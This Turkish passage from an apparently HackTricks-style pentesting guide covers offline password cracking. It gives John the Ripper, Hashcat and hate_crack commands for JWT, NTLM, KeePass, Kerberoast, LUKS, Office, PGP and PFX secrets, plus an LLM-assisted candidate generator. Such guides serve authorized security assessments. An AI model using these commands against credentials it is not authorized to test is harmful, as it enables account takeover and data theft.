Bir PDF Sahip parolasını kırmak için şuna göz atın: [https://blog.didierstevens.com/2022/06/27/quickpost-cracking-pdf-owner-passwords/](https://blog.didierstevens.com/2022/06/27/quickpost-cracking-pdf-owner-passwords/)

### JWT

```bash
git clone https://github.com/Sjord/jwtcrack.git
cd jwtcrack

#Bruteforce using crackjwt.py
python crackjwt.py eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJkYXRhIjoie1widXNlcm5hbWVcIjpcImFkbWluXCIsXCJyb2xlXCI6XCJhZG1pblwifSJ9.8R-KVuXe66y_DXVOVgrEqZEoadjBnpZMNbLGhM8YdAc /usr/share/wordlists/rockyou.txt

#Bruteforce using john
python jwt2john.py eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJkYXRhIjoie1widXNlcm5hbWVcIjpcImFkbWluXCIsXCJyb2xlXCI6XCJhZG1pblwifSJ9.8R-KVuXe66y_DXVOVgrEqZEoadjBnpZMNbLGhM8YdAc > jwt.john
john jwt.john #It does not work with Kali-John
```

### <span class="translation-source-anchor" id="ntlm-cracking"></span>NTLM kırma

```bash
Format:USUARIO:ID:HASH_LM:HASH_NT:::
john --wordlist=/usr/share/wordlists/rockyou.txt --format=NT file_NTLM.hashes
hashcat -a 0 -m 1000 --username file_NTLM.hashes /usr/share/wordlists/rockyou.txt --potfile-path salida_NT.pot
```

### KeePass

```bash
sudo apt-get install -y kpcli #Install keepass tools like keepass2john
keepass2john file.kdbx > hash #The keepass is only using password
keepass2john -k <file-password> file.kdbx > hash # The keepass is also using a file as a needed credential
#The keepass can use a password and/or a file as credentials, if it is using both you need to provide them to keepass2john
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

### <span class="translation-source-anchor" id="keberoasting"></span>Kerberoasting

```bash
john --format=krb5tgs --wordlist=passwords_kerb.txt hashes.kerberoast
hashcat -m 13100 --force -a 0 hashes.kerberoast passwords_kerb.txt
./tgsrepcrack.py wordlist.txt 1-MSSQLSvc~sql01.medin.local~1433-MYDOMAIN.LOCAL.kirbi
```

### <span class="translation-source-anchor" id="lucks-image"></span>LUKS görüntüsü

#### <span class="translation-source-anchor" id="method-1"></span>Yöntem 1

Kurulum: [https://github.com/glv2/bruteforce-luks](https://github.com/glv2/bruteforce-luks)

```bash
bruteforce-luks -f ./list.txt ./backup.img
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

#### <span class="translation-source-anchor" id="method-2"></span>Yöntem 2

```bash
cryptsetup luksDump backup.img #Check that the payload offset is set to 4096
dd if=backup.img of=luckshash bs=512 count=4097 #Payload offset +1
hashcat -m 14600 -a 0 luckshash  wordlists/rockyou.txt
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

Başka bir LUKS kaba kuvvet öğreticisi: [http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1](http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1)

### MySQL

```bash
#John hash format
<USERNAME>:$mysqlna$<CHALLENGE>*<RESPONSE>
dbuser:$mysqlna$112233445566778899aabbccddeeff1122334455*73def07da6fba5dcc1b19c918dbd998e0d1f3f9d
```

### <span class="translation-source-anchor" id="pgpgpg-private-key"></span>PGP/GPG özel anahtarı

```bash
gpg2john private_pgp.key #This will generate the hash and save it in a file
john --wordlist=/usr/share/wordlists/rockyou.txt ./hash
```

### Cisco

<figure><img src="../images/image (663).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="dpapi-master-key"></span>DPAPI Anahtarı

[https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py](https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py) kullanın ve ardından john

### <span class="translation-source-anchor" id="open-office-pwd-protected-column"></span>Open Office Parolayla Korunan Sütun

Bir sütunu parolayla korunan bir xlsx dosyanız varsa, korumayı kaldırabilirsiniz:

- **Dosyayı Google Drive'a yükleyin** , parola otomatik olarak kaldırılacaktır
- **Korumayı** **manuel olarak** kaldırmak için:

```bash
unzip file.xlsx
grep -R "sheetProtection" ./*
# Find something like: <sheetProtection algorithmName="SHA-512"
hashValue="hFq32ZstMEekuneGzHEfxeBZh3hnmO9nvv8qVHV8Ux+t+39/22E3pfr8aSuXISfrRV9UVfNEzidgv+Uvf8C5Tg" saltValue="U9oZfaVCkz5jWdhs9AA8nA" spinCount="100000" sheet="1" objects="1" scenarios="1"/>
# Remove that line and rezip the file
zip -r file.xls .
```

### <span class="translation-source-anchor" id="pfx-certificates"></span>PFX Sertifikaları

```bash
# From https://github.com/Ridter/p12tool
./p12tool crack -c staff.pfx -f /usr/share/wordlists/rockyou.txt
# From https://github.com/crackpkcs12/crackpkcs12
crackpkcs12 -d /usr/share/wordlists/rockyou.txt ./cert.pfx
```

## <span class="translation-source-anchor" id="tools"></span>Araçlar

**Örnek hash'ler:** [https://openwall.info/wiki/john/sample-hashes](https://openwall.info/wiki/john/sample-hashes)

### <span class="translation-source-anchor" id="hash-identifier"></span>Hash tanımlayıcı

```bash
hash-identifier
> <HASH>
```

### <span class="translation-source-anchor" id="wordlists-1"></span>Kelime listeleri

- **Rockyou**
- [**Olası Kelime Listeleri**](https://github.com/berzerk0/Probable-Wordlists)
- [**Kaonashi**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/wordlists)
- [**Seclists - Parolalar**](https://github.com/danielmiessler/SecLists/tree/master/Passwords)

### <span class="translation-source-anchor" id="wordlist-generation-tools"></span>**Kelime Listesi Oluşturma Araçları**

- [**kwprocessor**](https://github.com/hashcat/kwprocessor): Ayarlanabilir temel karakterler, tuş eşlemi ve rotalarla gelişmiş klavye yolu oluşturucu.

```bash
kwp64.exe basechars\custom.base keymaps\uk.keymap routes\2-to-10-max-3-direction-changes.route -o D:\Tools\keywalk.txt
```

### <span class="translation-source-anchor" id="john-mutation"></span>John mutasyonu

_**/etc/john/john.conf**_ dosyasını okuyup yapılandırın

```bash
john --wordlist=words.txt --rules --stdout > w_mutated.txt
john --wordlist=words.txt --rules=all --stdout > w_mutated.txt #Apply all rules
```

### Hashcat

#### <span class="translation-source-anchor" id="hashcat-attacks"></span>Hashcat saldırıları

- Kurallarla **kelime listesi saldırısı** (`-a 0`)

**Hashcat** zaten **kurallar içeren bir klasörle** birlikte gelir, ancak [**burada başka ilginç kurallar**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/rules) bulabilirsiniz.

```
hashcat.exe -a 0 -m 1000 C:\Temp\ntlm.txt .\rockyou.txt -r rules\best64.rule
```

#### <span class="translation-source-anchor" id="explain-and-profile-rule-files"></span>Kural dosyalarını açıklama ve profilleme

Hashcat kuralları işlem kodlarını soldan sağa yürütür. İşlemler sıfırıncı konumda uygulandığında bunu yanlış okumak kolaydır: `^e ^h ^t`, önce `e`, sonra `h`, ardından `t` ekler ve böylece `password` sözcüğünü `thepassword` hâline getirir. Değiştirmeler büyük/küçük harfe duyarlı bayt karşılaştırmalarıdır; bu nedenle `sa@` gibi bir kural, büyük harfli `A` için işlem yapmaz. Bilinmeyen kuralları GPU zamanını harcamadan önce temsili küçük harfli, büyük harfli ve büyük-küçük harf karışık temel sözcüklerle test edin.<sup>[[6]](#references)[[9]](#references)</sup>

[HashcatRosetta](https://github.com/bandrel/HashcatRosetta), her ara adayı gösterebilir ve eksiksiz bir kural dosyasındaki işlem kodu dağılımını özetleyebilir. Statik işlem kodu sayımları, bir dosyanın çoğunlukla karakter ekleyip eklemediğini, başına karakter ekleyip eklemediğini, karakterleri değiştirip değiştirmediğini veya karakterleri kesip kesmediğini gösterir. Kuralların bir parolanın kırılacağını kanıtlamazlar; ancak hedef kitlenin gözlemlenen parola kalıplarına uyan bir kural kümesi seçmeye yardımcı olurlar.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
uv tool install git+https://github.com/bandrel/HashcatRosetta.git
hashcat-rosetta --explain '^e ^h ^t' --baseword password
hashcat-rosetta rules.rule --analyze-rules
```

#### <span class="translation-source-anchor" id="reduce-redundant-rules-with-debug-logs"></span>Hata ayıklama günlükleriyle gereksiz kuralları azaltın

Hashcat hata ayıklama modu, kural dönüşümlerini olağan durum ve sonuç çıktılarından ayrı kaydeder. `4` modu `baseword:rule:candidate` biçiminde yazar; `5` modu kaynak sözcük listesini ekler. `--debug-file` seçeneğini her zaman açıkça belirtin. Aksi takdirde Hashcat profil dizinindeki `hashcat.debugfile` dosyasını açar; stdout'u yönlendirmek bu kayıtları değil, konsol akışını yakalar. Hata ayıklama dosyaları ekleme modunda açılır. Bu nedenle yeni bir ölçümden önce eski dosyayı silin veya arşivleyip yenileyin; düz metin temel sözcükler ve adaylar içerdiğinden dosyayı koruyun.<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
rm -f debug.txt
hashcat -m 1000 -a 0 --debug-mode 5 --debug-file debug.txt \
  -r rules.rule hashes.txt wordlist.txt
hashcat-rosetta debug.txt --rules --metric candidates --top 25
hashcat-rosetta debug.txt --basewords --detail
hashcat-rosetta debug.txt --wordlists --detail
hashcat-rosetta debug.txt --export report.json --format json
```

En sık uygulanan kuralları bulmak için `frequency`, farklı giriş kapsamını ölçmek için `basewords` ve farklı çıktıları saymak için `candidates` kullanın. Kural budamak için genellikle en iyi başlangıç noktası aday sıralamasıdır; çünkü sık uygulanan bir kural bile birçok girdiyi yinelenen adaylara dönüştürebilir. En değerli kuralları daha küçük bir dosyaya kopyalayın, kalan karmalara karşı yeniden çalıştırın ve çalıştırmalar arasındaki raporları karşılaştırın. `5` modu ayrıca her kaynak sözcük listesinin yararlı temel sözcükler sağlayıp sağlamadığını gösterir; verideki iki nokta üst üste işaretleri otomatik algılamayı belirsizleştirdiğinde ayrıştırmayı zorlamak için `--debug-mode 4` veya `--debug-mode 5` kullanın.<sup>[[6]](#references)[[9]](#references)</sup>

- **Sözcük listesi birleştirici** saldırısı

Hashcat ile **2 sözcük listesini 1 listede birleştirmek** mümkündür.\
1\. listede **"hello"** sözcüğü, ikinci listede ise **"world"** ve **"earth"** sözcüklerinin bulunduğu 2 satır olduğunu varsayalım. `helloworld` ve `helloearth` sözcükleri oluşturulur.

```bash
# This will combine 2 wordlists
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt

# Same attack as before but adding chars in the newly generated words
# In the previous example this will generate:
## hello-world!
## hello-earth!
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt -j $- -k $!
```

#### <span class="translation-source-anchor" id="grammar-driven-combinator-attacks-encrypted-office-example"></span>Dilbilgisi temelli birleştirici saldırıları (şifrelenmiş Office örneği)

Bir parola uzun olabilir ve bilinen bir dilbilgisi kalıbını izlediğinde, birkaç karakter sınıfı içerse bile **etkin arama alanı** küçük olabilir. Yetkili bir değerlendirme sırasında elde edilen şifrelenmiş bir Office belgesi için `office2john.py` parola doğrulama kaydını çıkarır; böylece çevrimiçi kilitlenme, hız sınırlaması veya MFA olmadan yerel tahmin yapılabilir. Belge şifrelemesini aşmaz.<sup>[[2]](#references)[[5]](#references)</sup>

Hashcat'in yalnızca doğrulayıcıyı alması için John'un başa eklediği dosya adı alanını kaldırın:<sup>[[2]](#references)</sup>

```bash
python3 /path/to/office2john.py secrets.xlsx | sed 's/^[^:]*://' > office.hash
head -c 40 office.hash; echo
```

Dosya uzantısı yerine çıkarılan önekten `-m` seçin. Hashcat, `$office$*2007*`, `$office$*2010*` ve `$office$*2013*` değerlerini sırasıyla `9400`, `9500` ve `9600` modlarına eşler; eski `$oldoffice$0/$1` ve `$oldoffice$3/$4` kayıtları ise sırasıyla `9700` ve `9800` modlarını kullanır.<sup>[[3]](#references)</sup>

Parola tekrar kullanımından, politikalardan, ipuçlarından veya kullanıcıyı tanıyan kişilerden edinilen bilgiler `<word><number><optional !><word>` gibi bir dilbilgisi ortaya çıkarıyorsa, bağımsız olarak listelenebilen öneki sol sözlük olarak oluşturun. Bu örnekte `0` ile `99` arasındaki sayılar denenir; aralığı ve dönüşümleri değerlendirmenin bulgularına göre değiştirin.<sup>[[5]](#references)</sup>

```bash
while IFS= read -r word; do
  for number in $(seq 0 99); do
    printf '%s%s\n%s%s!\n' "$word" "$number" "$word" "$number"
  done
done < words.txt > wordsAndNumbers.txt
```

Hashcat'in `1` numaralı saldırı modu, sağ sözlüğün her satırını sol sözlüğün her satırının sonuna ekler; böylece `L` ve `R` satır içeren dosyalar, uygulanan kurallardan önce `L × R` aday üretir. Aşağıdaki komut özellikle eski bir `$oldoffice$3/$4` kaydı içindir; diğer Office biçimleri için modu değiştirin.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
hashcat -m 9800 -a 1 office.hash wordsAndNumbers.txt english-88k-upper.txt
```

Bu ön işleme yaklaşımı çevrimdışı doğrulanabilen diğer biçimlere de uygulanabilir: nominal uzunluğun tamamını kaba kuvvetle denemek yerine, tek bir bileşen için yalnızca olası büyük/küçük harf kullanımlarını, tarihleri, ayraçları, rakamları veya noktalama işaretlerini listeleyin, ardından bunları kalan bileşenle birleştirin.<sup>[[4]](#references)[[5]](#references)</sup>

- **Maske saldırısı** (`-a 3`)

```bash
# Mask attack with simple mask
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt ?u?l?l?l?l?l?l?l?d

hashcat --help #will show the charsets and are as follows
? | Charset
===+=========
l | abcdefghijklmnopqrstuvwxyz
u | ABCDEFGHIJKLMNOPQRSTUVWXYZ
d | 0123456789
h | 0123456789abcdef
H | 0123456789ABCDEF
s | !"#$%&'()*+,-./:;<=>?@[\]^_`{|}~
a | ?l?u?d?s
b | 0x00 - 0xff

# Mask attack declaring custom charset
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt -1 ?d?s ?u?l?l?l?l?l?l?l?1
## -1 ?d?s defines a custom charset (digits and specials).
## ?u?l?l?l?l?l?l?l?1 is the mask, where "?1" is the custom charset.

# Mask attack with variable password length
## Create a file called masks.hcmask with this content:
?d?s,?u?l?l?l?l?1
?d?s,?u?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?l?1
## Use it to crack the password
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt .\masks.hcmask
```

#### <span class="translation-source-anchor" id="validate-hcmask-files-before-a-run"></span>Bir çalıştırmadan önce `.hcmask` dosyalarını doğrulayın

Bozuk bir satır geçerli maskelerin arasında gözden kaçabilir; bu nedenle saldırıyı başlatmadan önce dosyanın tamamını ve tahmini anahtar uzayını doğrulayın. HashcatRosetta, herhangi bir maske geçersiz olduğunda hatalı satırı bildirir ve sıfır olmayan bir durum kodu döndürür; bu da kontrolü betikler veya CI için uygun kılar.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
hashcat-rosetta masks.hcmask --verify-masks
```

Maske dosyalarını genel amaçlı CSV veya metin ayrıştırıcılarıyla normalleştirmeyin. Hashcat, `?1` ile `?8` arasındaki özel karakter kümelerini destekler, `#` karakterini yalnızca ilk bayt olduğunda yorum satırı sayar ve `?` belirteçlerini yorumlamadan önce ters eğik çizgi kaçışlarını tek geçişte kaldırır. Bu nedenle `#` öncesindeki baştaki boşluk maske verisidir ve kaçış kullanımı, bir dizinin düz karakter mi yoksa karakter kümesi belirteci mi olacağını değiştirebilir.<sup>[[6]](#references)[[9]](#references)</sup>

- Sözcük listesi + Maske (`-a 6`) / Maske + Sözcük listesi (`-a 7`) saldırısı

```bash
# Mask numbers will be appended to each word in the wordlist
hashcat.exe -a 6 -m 1000 C:\Temp\ntlm.txt \wordlist.txt ?d?d?d?d

# Mask numbers will be prepended to each word in the wordlist
hashcat.exe -a 7 -m 1000 C:\Temp\ntlm.txt ?d?d?d?d \wordlist.txt
```

#### <span class="translation-source-anchor" id="target-trained-hashcat-passes-with-hate_crack"></span>hate_crack ile hedefe göre eğitilmiş Hashcat geçişleri

[hate_crack](https://github.com/trustedsec/hate_crack), bir hash dosyanız ve Hashcat modunu bildiğiniz durumda yerel Hashcat geçişlerini düzenler. Hashcat'in kendisi ayrıca yüklenmelidir. Alt modüllerle birlikte klonlayın, `make` komutunu çalıştırın ve ardından etkileşimli bir oturum başlatın; örnekteki `1000` modu NTLM içindir, evrensel bir varsayılan değildir. PCFG ve PRINCE-LING seçeneklerini kullanmadan önce mevcut klonlarda `git submodule update --init --recursive` komutunu çalıştırmak gerekir.<sup>[[13]](#references)[[14]](#references)</sup>

```bash
git clone --recurse-submodules https://github.com/trustedsec/hate_crack.git
cd hate_crack
make
hate_crack hashes.txt 1000
```

**Kurtarılan açık metinlerden bir dilbilgisi öğrenin.** Önce bir sözlük/kural geçişi çalıştırın, ardından hedefle ilgili açık metinlerle `pcfg_cracker` modelini eğitin. `config.json` dosyasındaki `pcfgRuleset` değerini eğitilmiş kural kümesine ayarlayın ve olası yapıları Hashcat'e aktarmak için PCFG'yi (menüde `20`) ya da dilbilgisi kılavuzlu bir PRINCE temel listesi oluşturmak için PRINCE-LING'i (`21`) seçin. İki oluşturucuyu `pcfgMaxCandidates` ve `pcfgPrinceLingMaxCandidates` ile sınırlandırın; hate_crack dilbilgisini sizin için eğitmez. PCFG, [kombinatör örneğindeki](#grammar-driven-combinator-attacks-encrypted-office-example) sabit dilbilgisinden farklı olarak, temel sözcük ile rakam ve sembollerin birleşimi gibi yapıların olasılığını öğrenir.<sup>[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
cd pcfg_cracker
python3 trainer.py -t ../target-plaintexts.txt -r TARGET
cd ..
# Set pcfgRuleset to TARGET in config.json, then select 20 or 21.
hate_crack hashes.txt 1000
```

**Bilinen parolalardan geriye doğru kuralları çıkarır.** Spoonman (menü `22`), mevcut oturumun boş olmayan `.out` dosyası da dâhil olmak üzere düz metin bir derlem alır ve gözlemlenen parolaları yeniden oluşturan küçük harfli temel sözcükler ile Hashcat kuralları türetir. Kuralları, derlemdeki kaç parolayı yeniden ürettiklerine göre sıralar. En üstteki %50 kapsama katmanıyla başlayın ve yalnızca ek anahtar uzayı bunu haklı çıkarıyorsa genişletin; kapsama alanını mutasyon değil eksik kök sözcük sınırlıyorsa türetilen temel sözcükleri diğer ilgili sözcük listeleriyle birleştirin. Hashcat bir kuralda en fazla 31 işleme izin verir ve konum alfabesi yalnızca `0`–`35` dizinlerini adresleyebilir; parola kodlanamadığında Spoonman, temel sözcüğün kendisini ve işlem yapmayan bir kuralı kullanır. Çok büyük derlemlerde bellek sınırlandırmalı sayaç tavanına ulaşılabilir; bu nedenle tam yeniden oluşturma varsaymak yerine bildirilen kapsama oranını okuyun. Çıktıyı bağımsız olarak yeniden kullanmadan önce [Hashcat kural davranışı](#explain-and-profile-rule-files) bölümüne bakın.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

**Mevcut kanıta uygun bir üretici seçin.** OMEN (`13`), bir parola listesinden karakter geçiş modeli eğitir ve `omenMaxCandidates` ile sınırlandırılmış olasılık sırasına göre adaylar üretir. Markov kaba kuvveti (`15`) bunun yerine mevcut `.out` dosyasındaki kırılmış parolalardan veya seçilen bir listeden `.hcstat2` tablosu oluşturup artımlı uzunluk aralığını deneyebilir. Hedefe ilişkin bilgi parolalar yerine düzyazı olduğunda N-gram (`16`), gzip girdisi de dâhil bir derlemi `ngramX.bin` dosyasına aktarır; varsayılan grup boyutu üçtür. Bunlar aynı aday listesinin üç kopyası değil, birbirine alternatif yöntemlerdir.<sup>[[11]](#references)[[13]](#references)[[14]](#references)</sup>

**Yalnızca küçük ve makul havuzları genişletin.** Permutation (`17`), her girdi sözcüğündeki tüm karakterleri yeniden sıralar; dolayısıyla tek bir sekiz karakterli sözcük bile `8!` sıralama üretir. Combipow (`19`), kısa bir parola öbeği sözcük havuzundan boş olmayan alt küme kombinasyonları üretir; `-s` boşluk ekler ve araç 63'ten fazla girdi satırını reddeder. Combinator (`6`), birden fazla sözcük listesini `--sepFill` aracılığıyla ayraçlarla birleştirebilir; sıradan iki liste birleştirme işlemi yukarıdaki [yerel Hashcat birleştiricisi](#hashcat-attacks) tarafından karşılanır.<sup>[[13]](#references)[[14]](#references)</sup>

**Geri bildirime dayalı saldırılara bütçe ayırın.** Fingerprint (`5`), her turda tüm derlemi yeniden genişletmek yerine, yeni kırılan parolaları giderek artan parça uzunluklarında yineli biçimde genişletir; kombinasyon anahtar uzayı eşiği, aşırı büyük bir `-a 1` geçişini atlar. Hybrid (`7`), çalışmayı `hcatHybridMaxRuntime` ile sınırlandırarak daha geniş `?a` öne/sona ekleme maskelerinden önce daha düşük maliyetli `?s?d` eklemelerini dener. Bu önemlidir; çünkü hibrit geçişin maliyeti, sözcük listesi boyutunun maske uzayıyla çarpımına bağlıdır. Bu nedenle büyük bir listeye uygulanan geniş bir maske, ilk geçişlerin maliyetini katbekat aşabilir.<sup>[[13]](#references)[[14]](#references)</sup>

**Yerel bir LLM ile kurtarılan parolalardan adaylar üretin.** İlk geçiş boş olmayan bir `<hashfile>.out` ürettikten sonra, hate_crack'in LLM saldırısı (ana menü `12`, **Kırılmış parolalar** alt menüsü `3`) hedefe özgü temel sözcükleri, yılları, son ekleri ve büyük/küçük harf kullanımını çıkarabilir, ardından yeni adayları Hashcat'e gönderebilir. Küçük derlemler kurtarılan düz metinleri model istemine ekleyebilir; daha büyük derlemler bunun yerine istatistiklere dönüştürülerek özetlenir. Bu yaklaşım, yalnızca yukarıdaki sabit [kuralları](#explain-and-profile-rule-files) veya [maskeleri](#hashcat-attacks) yeniden oynatmak yerine gözlemlenen kullanım biçimlerini geneller.<sup>[[13]](#references)[[14]](#references)</sup>

hate_crack'in `.env` dosyasında önceden hizmete sunulmuş yerel bir Ollama modeli yapılandırın; model otomatik olarak indirilmez. `OLLAMA_NO_CLOUD=true`, bulut etiketli modelleri ve site dışı uç nokta adreslerini reddeder. Tek başına localhost uç noktası yeterli değildir: Ollama, `-cloud` modelini uzaktan vekil sunucu üzerinden çalıştırabilir ve istemler kurtarılan düz metinleri veya derlem istatistiklerini içerebilir. Bu ayar özel ağ uç noktalarına yine de izin verir ve aktarım vekil sunucusunu engelleyemez; bu nedenle istemci verilerini göndermeden önce çıkarım yolunu doğrulayın.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

```dotenv
LLM_BACKEND=ollama
OLLAMA_HOST=localhost:11434
OLLAMA_MODEL=qwen3:4b-instruct
OLLAMA_NO_CLOUD=true
```

```bash
hate_crack hashes.txt 1000
# Select 12 (LLM Attack), then 3 (Cracked passwords).
```

Daha büyük bir bütçe ayırmadan önce aday verimini daha ucuz kural, maske ve hedef üzerinde eğitilmiş geçişlerle karşılaştırın. Model tahminler üretir; Hashcat ise bunları karmalara karşı sınamaya devam eder.<sup>[[13]](#references)[[14]](#references)</sup>

#### <span class="translation-source-anchor" id="hashcat-modes"></span>Hashcat modları

```bash
hashcat --example-hashes | grep -B1 -A2 "NTLM"
```

Linux karmalarını kırma - /etc/shadow dosyası

```
 500 | md5crypt $1$, MD5(Unix)                          | Operating-Systems
3200 | bcrypt $2*$, Blowfish(Unix)                      | Operating-Systems
7400 | sha256crypt $5$, SHA256(Unix)                    | Operating-Systems
1800 | sha512crypt $6$, SHA512(Unix)                    | Operating-Systems
```

Windows karmalarını kırma

```
3000 | LM                                               | Operating-Systems
1000 | NTLM                                             | Operating-Systems
```

Yaygın uygulama karmalarını kırma

```
  900 | MD4                                              | Raw Hash
    0 | MD5                                              | Raw Hash
 5100 | Half MD5                                         | Raw Hash
  100 | SHA1                                             | Raw Hash
10800 | SHA-384                                          | Raw Hash
 1400 | SHA-256                                          | Raw Hash
 1700 | SHA-512                                          | Raw Hash
```



## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [GoBruteforcer’ın iç yüzü: Yapay zekâ tarafından oluşturulan sunucu varsayılanları, zayıf parolalar ve kripto odaklı kampanyalar](https://research.checkpoint.com/2026/inside-gobruteforcer-ai-generated-server-defaults-weak-passwords-and-crypto-focused-campaigns/)
- [2] [John the Ripper `office2john.py` dönüştürücüsünün kaynak kodu](https://github.com/openwall/john/blob/bleeding-jumbo/run/office2john.py)
- [3] [Hashcat örnek karmaları ve Microsoft Office modları](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [4] [Hashcat birleştirici saldırısı](https://hashcat.net/wiki/doku.php?id=combinator_attack)
- [5] [Kimlik bilgileri için varlık planlaması](https://pentestpartners.com/security-blog/estate-planning-of-credentials)
- [6] [HashcatRosetta deposu](https://github.com/bandrel/HashcatRosetta)
- [7] [Hashcat hata ayıklama dosyası uygulaması](https://github.com/hashcat/hashcat/blob/master/src/debugfile.c)
- [8] [Hashcat komut satırı yardımı](https://github.com/hashcat/hashcat/blob/master/docs/hashcat-help.md)
- [9] [HashcatRosetta: Parola Kırmanın Rosetta Taşı’nı Okumak](https://trustedsec.com/blog/hashcatrosetta-reading-the-rosetta-stone-of-password-cracking)
- [10] [PCFG Cracker deposu ve kullanımı](https://github.com/lakiw/pcfg_cracker)
- [11] [OMEN deposu ve kullanıcı kılavuzu](https://github.com/RUB-SysSec/OMEN)
- [12] [Spoonman’ın özgün sorunu ve kural türetme tasarımı](https://github.com/trustedsec/hate_crack/issues/169)
- [13] [hate_crack deposu ve saldırı belgeleri](https://github.com/trustedsec/hate_crack)
- [14] [2.0’dan Beri hate_crack’teki Yenilikler](https://trustedsec.com/blog/whats-new-in-hate-crack-since-2-0)
- [15] [hate_crack LLM hedef politikası](https://github.com/trustedsec/hate_crack/blob/main/hate_crack/llm.py)
- [16] [bkcrack kullanımı](https://github.com/kimci86/bkcrack/blob/master/readme.md)
- [17] [bkcrack bilinen açık metin öğreticisi](https://github.com/kimci86/bkcrack/blob/master/example/tutorial.md)
- [18] [BruteSpray deposu ve kullanımı](https://github.com/x90skysn3k/brutespray)
- [19] [bruter deposu ve kullanımı](https://github.com/vflame6/bruter)
- [20] [Cobalt Strike kullanıcı kılavuzu: Team Server'ı başlatma](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/welcome_starting-cs-team-server.htm)
- [21] [Neo4j yapılandırma ayarları: `dbms.security.auth_max_failed_attempts` ve `dbms.security.auth_lock_time`](https://neo4j.com/docs/operations-manual/current/configuration/configuration-settings/#config_dbms.security.auth_max_failed_attempts)
- [22] [Vault kullanıcı kilitlemesi](https://developer.hashicorp.com/vault/docs/concepts/user-lockout)
{{#include ../banners/hacktricks-training.md}}
